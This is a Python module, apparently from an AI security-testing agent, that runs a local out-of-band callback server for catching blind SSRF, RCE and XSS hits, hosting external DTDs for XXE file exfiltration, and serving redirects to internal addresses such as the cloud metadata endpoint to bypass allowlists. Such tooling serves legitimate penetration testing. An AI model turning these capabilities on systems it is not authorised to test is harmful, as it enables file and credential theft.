"""Local Out-of-Band (OOB) Callback, Custom-DTD & HTTP Redirector Server.

Solves three critical blind-vulnerability testing gaps:
1. **Blind SSRF / RCE / XSS Correlation**: Captures incoming HTTP callbacks with
   cryptographic correlation tokens, headers, query strings, and bodies when
   external OAST services (``*.oast.fun``) are unreachable from private/Docker targets.
2. **Blind OOB XXE DTD Hosting**: Serves custom ``.dtd`` / XML / SVG payloads
   with exact ``Content-Type`` headers so XML parsers can fetch external DTDs
   and exfiltrate file contents via follow-up callback URLs.
3. **SSRF Redirect-Bypass Hosting**: Serves ``302 Found`` / ``307 Temporary Redirect``
   responses pointing at internal targets (``http://169.254.169.254/``, ``http://127.0.0.1:...``)
   to bypass first-hop URL allowlists.
"""

from __future__ import annotations

import asyncio
import json
import logging
import secrets
from datetime import UTC, datetime
from typing import Any
from urllib.parse import parse_qs, urlsplit

from agents import function_tool


logger = logging.getLogger(__name__)


_routes: dict[str, dict[str, Any]] = {}
_hits: list[dict[str, Any]] = []
_server: asyncio.AbstractServer | None = None
_bound_port: int = 0
_server_lock = asyncio.Lock()


def clear_callbacks_state() -> None:
    """Clear registered routes and recorded callback hits."""
    _routes.clear()
    _hits.clear()


async def stop_callback_server() -> None:
    """Stop the running callback server if active."""
    global _server, _bound_port  # noqa: PLW0603
    async with _server_lock:
        if _server is not None:
            _server.close()
            await _server.wait_closed()
            _server = None
            _bound_port = 0


async def _handle_client(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
    try:
        raw = await asyncio.wait_for(reader.read(65536), timeout=5.0)
        if not raw:
            return
        head_bytes, _, body_bytes = raw.partition(b"\r\n\r\n")
        head_lines = head_bytes.decode("iso-8859-1", errors="replace").split("\r\n")
        req_line = head_lines[0] if head_lines else "GET / HTTP/1.1"
        parts = req_line.split(" ")
        method = parts[0] if parts else "GET"
        raw_target = parts[1] if len(parts) >= 2 else "/"

        split_target = urlsplit(raw_target)
        path = split_target.path or "/"
        query = split_target.query or ""

        headers: dict[str, str] = {}
        for line in head_lines[1:]:
            if ":" in line:
                k, v = line.split(":", 1)
                headers[k.strip()] = v.strip()

        peer = writer.get_extra_info("peername")
        client_ip = str(peer[0]) if isinstance(peer, tuple) and peer else "unknown"

        hit_record: dict[str, Any] = {
            "id": f"hit-{secrets.token_hex(4)}",
            "method": method,
            "path": path,
            "query": query,
            "query_params": dict(parse_qs(query, keep_blank_values=True)),
            "headers": headers,
            "body": body_bytes.decode("utf-8", errors="replace")[:4096],
            "client_ip": client_ip,
            "timestamp": datetime.now(UTC).strftime("%Y-%m-%d %H:%M:%S UTC"),
        }
        _hits.append(hit_record)

        route = _routes.get(path)
        if route is None:
            # Default 200 OK listener response
            resp_body = b"OK"
            resp_head = (
                "HTTP/1.1 200 OK\r\n"
                "Content-Type: text/plain; charset=utf-8\r\n"
                f"Content-Length: {len(resp_body)}\r\n"
                "Access-Control-Allow-Origin: *\r\n"
                "Connection: close\r\n\r\n"
            ).encode("iso-8859-1")
            writer.write(resp_head + resp_body)
        else:
            status_code = int(route.get("status_code") or 200)
            content_type = str(route.get("content_type") or "text/plain; charset=utf-8")
            redirect_loc = route.get("redirect_location")
            body_bytes_out = str(route.get("response_body") or "").encode("utf-8")
            reason_phrase = "Found" if status_code in {301, 302, 303, 307, 308} else "OK"
            resp_lines = [
                f"HTTP/1.1 {status_code} {reason_phrase}",
                f"Content-Type: {content_type}",
                f"Content-Length: {len(body_bytes_out)}",
                "Access-Control-Allow-Origin: *",
                "Connection: close",
            ]
            if redirect_loc:
                resp_lines.append(f"Location: {redirect_loc}")
            head_bytes_out = ("\r\n".join(resp_lines) + "\r\n\r\n").encode("iso-8859-1")
            writer.write(head_bytes_out + body_bytes_out)
        await writer.drain()
    except Exception:  # noqa: BLE001
        logger.debug("Callback client read error", exc_info=True)
    finally:
        writer.close()


async def ensure_callback_server(port: int = 0) -> int:
    """Start the local callback HTTP server if not already running and return its port."""
    global _server, _bound_port  # noqa: PLW0603
    async with _server_lock:
        if _server is not None and _bound_port > 0:
            return _bound_port
        srv = await asyncio.start_server(_handle_client, host="127.0.0.1", port=port)
        sockets: list[Any] = list(srv.sockets or [])
        actual_port = int(sockets[0].getsockname()[1]) if sockets else port
        _server = srv
        _bound_port = actual_port
        return actual_port


@function_tool(strict_mode=False)
async def configure_callback_endpoint(
    path: str = "/oob",
    response_body: str = "OK",
    status_code: int = 200,
    content_type: str = "text/plain",
    redirect_location: str | None = None,
) -> str:
    """Start the local OOB callback HTTP server and configure a custom payload, DTD, or redirect.

    Use this tool to:
    1. Catch Blind SSRF, Blind RCE, or Blind XSS callbacks with a unique correlation token.
    2. Host an external XML DTD (e.g. ``path="/evil.dtd"``, ``content_type="application/xml-dtd"``)
       for Out-of-Band XXE file exfiltration.
    3. Host an HTTP ``302`` redirector (e.g. ``status_code=302``,
       ``redirect_location="http://169.254.169.254/latest/meta-data/"``) for SSRF allowlist tests.

    Args:
        path: URL path on the callback server (e.g. ``/evil.dtd``, ``/redirect``, ``/oob``).
        response_body: Body content to serve when the target requests ``path`` (e.g. DTD contents).
        status_code: HTTP status code to return (default ``200``; use ``302`` or ``307``).
        content_type: MIME ``Content-Type`` header (e.g. ``application/xml-dtd``).
        redirect_location: Optional target ``Location`` URL when serving a ``301/302/307`` redirect.
    """
    norm_path = "/" + (path or "oob").strip().lstrip("/")
    corr_token = f"oob-{secrets.token_hex(6)}"
    actual_port = await ensure_callback_server(0)

    status = int(status_code)
    if redirect_location and status == 200:
        status = 302

    route_cfg: dict[str, Any] = {
        "path": norm_path,
        "response_body": response_body or "",
        "status_code": status,
        "content_type": content_type or "text/plain",
        "redirect_location": (redirect_location or "").strip() or None,
        "correlation_token": corr_token,
    }
    _routes[norm_path] = route_cfg
    base_url = f"http://127.0.0.1:{actual_port}{norm_path}"
    tokenized_url = f"{base_url}?token={corr_token}"

    return json.dumps(
        {
            "success": True,
            "port": actual_port,
            "endpoint_url": base_url,
            "tokenized_callback_url": tokenized_url,
            "correlation_token": corr_token,
            "route": route_cfg,
        }
    )


@function_tool(strict_mode=False)
def check_callback_hits(
    path_filter: str | None = None,
    token_filter: str | None = None,
) -> str:
    """Check captured Out-of-Band (OOB) HTTP requests received by the local callback server.

    Args:
        path_filter: Optional substring filter on the request path (e.g. ``/evil.dtd`` or ``/oob``).
        token_filter: Optional correlation token or substring to search across query/body/headers.
    """
    items = list(_hits)
    if path_filter and path_filter.strip():
        sub = path_filter.strip().lower()
        items = [h for h in items if sub in str(h.get("path") or "").lower()]
    if token_filter and token_filter.strip():
        tok = token_filter.strip().lower()
        items = [
            h
            for h in items
            if tok in str(h.get("query") or "").lower()
            or tok in str(h.get("body") or "").lower()
            or tok in str(h.get("path") or "").lower()
            or tok in json.dumps(h.get("headers") or {}).lower()
        ]
    return json.dumps(
        {
            "success": True,
            "hit_count": len(items),
            "verified_oob_interaction": len(items) > 0,
            "hits": items,
        }
    )
